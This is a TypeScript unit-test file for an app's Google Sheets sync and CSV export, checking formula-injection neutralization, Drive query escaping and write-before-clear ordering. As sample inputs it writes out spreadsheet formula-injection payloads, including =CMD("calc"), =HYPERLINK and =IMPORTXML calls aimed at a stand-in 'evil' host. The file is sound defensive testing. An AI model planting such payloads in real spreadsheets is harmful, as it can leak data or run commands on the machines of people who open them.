import { afterEach, describe, expect, it, vi } from 'vitest';
import {
  listDriveSpreadsheets,
  readSheetValues,
  syncKsbDataToSpreadsheet,
} from '../../src/lib/googleSheetsApi.ts';
import type { ServiceOrder, ServiceTariffCategory } from '../../src/types.ts';
import { escapeCsvCell, sanitizeSpreadsheetCell } from '../../src/utils/format.ts';

function jsonResponse(payload: unknown, status = 200): Response {
  return new Response(JSON.stringify(payload), {
    status,
    headers: { 'Content-Type': 'application/json' },
  });
}

describe('Phase 2B Unit: CSV/Sheets Formula Neutralization, Write-First Sync & Escaping (SEC-07, BUG-05, GAP-08)', () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it('neutralizes formula payloads in both Sheets cells and RFC4180 CSV exports', () => {
    expect(sanitizeSpreadsheetCell('=CMD("calc")')).toBe('\'=CMD("calc")');
    expect(sanitizeSpreadsheetCell('+1+1')).toBe("'+1+1");
    expect(sanitizeSpreadsheetCell('-2+3')).toBe("'-2+3");
    expect(sanitizeSpreadsheetCell('@SUM(A1:A5)')).toBe("'@SUM(A1:A5)");
    expect(sanitizeSpreadsheetCell('  =HYPERLINK("http://evil")')).toBe(
      '\'  =HYPERLINK("http://evil")'
    );
    expect(sanitizeSpreadsheetCell('\t=1+1')).toBe("'\t=1+1");
    expect(sanitizeSpreadsheetCell('\r=1+1')).toBe("'\r=1+1");
    // Numeric primitives remain numbers for currency columns
    expect(sanitizeSpreadsheetCell(150000)).toBe(150000);
    expect(sanitizeSpreadsheetCell('Jl. Merdeka 10')).toBe('Jl. Merdeka 10');

    expect(escapeCsvCell('=1+1')).toBe("'=1+1");
    expect(escapeCsvCell('+628123456')).toBe("'+628123456");
    expect(escapeCsvCell('=1+1, "quoted"')).toBe('"\'=1+1, ""quoted"""');
    expect(escapeCsvCell('Normal, "quoted"')).toBe('"Normal, ""quoted"""');
  });

  it('uses A1:Z full-column default range in readSheetValues and escapes backslashes + quotes in Drive query', async () => {
    const fetchMock = vi
      .spyOn(globalThis, 'fetch')
      .mockImplementation(async (input) => {
        const url = String(input);
        if (url.includes('/values/')) {
          return jsonResponse({ values: Array.from({ length: 550 }, (_, i) => [`Row-${i + 1}`]) });
        }
        return jsonResponse({ files: [] });
      });

    const rows = await readSheetValues('token-1', 'sheet-123', 'Orders');
    expect(rows).toHaveLength(550);
    const valuesCallUrl = String(fetchMock.mock.calls[0]?.[0] ?? '');
    expect(decodeURIComponent(valuesCallUrl)).toContain("'Orders'!A1:Z");

    await listDriveSpreadsheets('token-1', "foo\\bar'baz");
    const driveCallUrl = new URL(String(fetchMock.mock.calls[1]?.[0] ?? ''));
    expect(driveCallUrl.searchParams.get('q')).toContain("name contains 'foo\\\\bar\\'baz'");
  });

  it('performs write-first RAW batchUpdate and never calls batchClear when batchUpdate fails (BUG-05)', async () => {
    const sampleOrder: ServiceOrder = {
      id: 'ord-1',
      invoiceNumber: 'KSB-261205-001',
      date: '2026-12-05',
      time: '09:00',
      customerName: '=IMPORTXML("http://evil","//a")',
      customerPhone: '081234567890',
      address: 'Jl. Test',
      area: 'Jakarta Selatan',
      leadSource: 'WhatsApp',
      status: 'Baru Masuk',
      categoryId: 'cuci_toren',
      categoryName: 'Jasa Cuci Toren Air',
      specId: 'spec-1',
      specLabel: 'Toren <= 1000L',
      conditionId: 'cond-1',
      conditionLabel: 'Normal',
      technicianId: null,
      technicianName: null,
      basePrice: 150000,
      conditionCost: 0,
      discount: 0,
      totalPrice: 150000,
      operationalCost: 0,
      technicianFee: 0,
      paymentStatus: 'Belum Bayar',
      paymentMethod: 'Transfer Bank',
      paidAmount: 0,
      notes: '+malicious',
      createdAt: '2026-12-05T01:00:00Z',
      updatedAt: '2026-12-05T01:00:00Z',
    };
    const sampleTariff: ServiceTariffCategory = {
      id: 'cuci_toren',
      code: '01',
      name: 'Jasa Cuci Toren Air',
      shortName: 'Cuci Toren',
      description: 'Desc',
      iconKey: 'cuci_toren',
      specLabel: 'Ukuran',
      conditionLabel: 'Kondisi',
      repeatCycleDays: 90,
      isActive: true,
      showOnPublic: true,
      sortOrder: 1,
      specs: [{ id: 'spec-1', label: 'Toren <= 1000L', basePrice: 150000 }],
      conditions: [{ id: 'cond-1', label: 'Normal', extraCost: 0 }],
    };

    const calledEndpoints: string[] = [];
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input) => {
      const url = String(input);
      calledEndpoints.push(url);
      if (url.includes('?fields=spreadsheetId')) {
        return jsonResponse({
          spreadsheetId: 'sheet-1',
          spreadsheetUrl: 'https://docs.google.com/spreadsheets/d/sheet-1',
          properties: { title: 'KSB Sheet' },
          sheets: [
            { properties: { sheetId: 1, title: 'Orders', gridProperties: { rowCount: 100, columnCount: 26 } } },
            { properties: { sheetId: 2, title: 'Pelanggan_CRM', gridProperties: { rowCount: 100, columnCount: 26 } } },
            { properties: { sheetId: 3, title: 'Master_Tarif', gridProperties: { rowCount: 100, columnCount: 26 } } },
          ],
        });
      }
      if (url.includes('/values/') && url.includes('A1%3AA')) {
        return jsonResponse({ values: [['Header'], ['r1'], ['r2'], ['r3'], ['r4']] });
      }
      if (url.includes(':batchUpdate')) {
        return jsonResponse({ error: { message: 'Quota exceeded' } }, 429);
      }
      return jsonResponse({});
    });

    await expect(
      syncKsbDataToSpreadsheet({
        accessToken: 'tok-1',
        spreadsheetId: 'sheet-1',
        orders: [sampleOrder],
        customers: [],
        tariffs: [sampleTariff],
      })
    ).rejects.toThrow(/Quota exceeded/);

    expect(calledEndpoints.some((u) => u.includes(':batchClear'))).toBe(false);

    // Now test happy path: batchUpdate succeeds with RAW + trailing rows cleared AFTER
    let capturedWriteBody: Record<string, unknown> | null = null;
    let capturedClearBody: Record<string, unknown> | null = null;
    vi.restoreAllMocks();
    vi.spyOn(globalThis, 'fetch').mockImplementation(async (input, init) => {
      const url = String(input);
      if (url.includes('?fields=spreadsheetId')) {
        return jsonResponse({
          spreadsheetId: 'sheet-1',
          spreadsheetUrl: 'https://docs.google.com/spreadsheets/d/sheet-1',
          properties: { title: 'KSB Sheet' },
          sheets: [
            { properties: { sheetId: 1, title: 'Orders', gridProperties: { rowCount: 100, columnCount: 26 } } },
            { properties: { sheetId: 2, title: 'Pelanggan_CRM', gridProperties: { rowCount: 100, columnCount: 26 } } },
            { properties: { sheetId: 3, title: 'Master_Tarif', gridProperties: { rowCount: 100, columnCount: 26 } } },
          ],
        });
      }
      if (url.includes('/values/')) {
        return jsonResponse({ values: [['Header'], ['r1'], ['r2'], ['r3'], ['r4'], ['r5']] });
      }
      if (url.includes(':batchUpdate')) {
        capturedWriteBody = JSON.parse(String(init?.body ?? '{}'));
        return jsonResponse({ totalUpdatedRows: 10 });
      }
      if (url.includes(':batchClear')) {
        capturedClearBody = JSON.parse(String(init?.body ?? '{}'));
        return jsonResponse({ clearedRanges: [] });
      }
      return jsonResponse({});
    });

    await syncKsbDataToSpreadsheet({
      accessToken: 'tok-1',
      spreadsheetId: 'sheet-1',
      orders: [sampleOrder],
      customers: [],
      tariffs: [sampleTariff],
    });

    expect(capturedWriteBody).not.toBeNull();
    expect(capturedWriteBody!.valueInputOption).toBe('RAW');
    const dataBlocks = capturedWriteBody!.data as { range: string; values: unknown[][] }[];
    const ordersRow1 = dataBlocks[0].values[1];
    expect(ordersRow1[3]).toBe('\'=IMPORTXML("http://evil","//a")');
    expect(ordersRow1[21]).toBe("'+malicious");

    expect(capturedClearBody).not.toBeNull();
    expect(capturedClearBody!.ranges as string[]).toContain("'Orders'!A3:Z6");
  });
});
